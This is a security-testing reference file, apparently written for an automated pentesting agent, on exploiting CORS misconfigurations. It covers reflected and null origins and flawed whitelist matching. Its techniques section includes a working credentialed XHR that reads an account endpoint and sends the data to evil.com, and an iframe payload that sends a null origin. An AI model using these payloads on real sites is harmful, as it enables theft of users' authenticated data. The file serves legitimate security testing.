---
name: cors
description: CORS misconfiguration — reflected/null origins and weak origin-whitelist parsing that let a malicious site read authenticated cross-origin data
---

# CORS Misconfiguration

A permissive `Access-Control-Allow-Origin` (ACAO) combined with `Access-Control-Allow-Credentials: true` (ACAC) lets an attacker page read authenticated responses cross-origin. CORS relaxes the same-origin policy for *reads*; misconfiguration turns that into data theft. CORS is not a CSRF defense.

## Attack Surface

- APIs returning sensitive data that set ACAO dynamically from the `Origin` header
- Endpoints with cookie/session auth reachable cross-origin
- Origin whitelists implemented with prefix/suffix/substring/regex matching
- Apps trusting `Origin: null` or HTTP-scheme subdomains

## Reconnaissance

Send requests with an arbitrary `Origin` header and inspect the response:
```
GET /api/account HTTP/1.1
Host: vulnerable.com
Origin: https://evil.com
Cookie: session=...
```
Flag these response shapes:
- `Access-Control-Allow-Origin: https://evil.com` (origin **reflected**) + `Access-Control-Allow-Credentials: true` → exploitable authenticated read.
- `Access-Control-Allow-Origin: null` accepted.
- `Access-Control-Allow-Origin: *` on an internal/intranet host (unauthenticated, but reaches otherwise-unreachable IP space via the victim's browser).

## Key Techniques

- **Reflected origin + credentials** — exfiltrate with a credentialed XHR from the attacker page:
  ```js
  var r = new XMLHttpRequest();
  r.open('GET', 'https://vulnerable.com/api/account', true);
  r.withCredentials = true;
  r.onload = () => location = '//evil.com/log?d=' + encodeURIComponent(r.responseText);
  r.send();
  ```
- **Whitelist parsing flaws** — suffix match (`endsWith("normal.com")`) → register `evilnormal.com`; prefix match (`startsWith("normal.com")`) → `normal.com.evil.net`; naive substring → embed the trusted string.
- **Trusted `null`** — a sandboxed iframe with a `data:` URI sends `Origin: null`:
  ```html
  <iframe sandbox="allow-scripts" src="data:text/html,<script>/* credentialed XHR + exfil */</script>"></iframe>
  ```
- **Insecure HTTP subdomain trust** — if an HTTPS app whitelists `http://sub.vulnerable.com`, a network attacker MITMs any plaintext request to that subdomain and issues a credentialed CORS read, breaking the app's TLS guarantees.

## Validation

1. Arbitrary `Origin` is reflected into ACAO **and** ACAC is `true` → confirmed (authenticated theft possible).
2. Demonstrate the exfil XHR reading victim data from an attacker origin.
3. For whitelist bugs, show the exact malicious origin accepted (suffix/prefix/null/http variant).

## False Positives

- ACAO reflects origin but ACAC absent/false and only public data returned — no credentialed theft (note it, low severity).
- ACAO is a fixed trusted origin, not reflected.
- Preflight rejects the credentialed request.
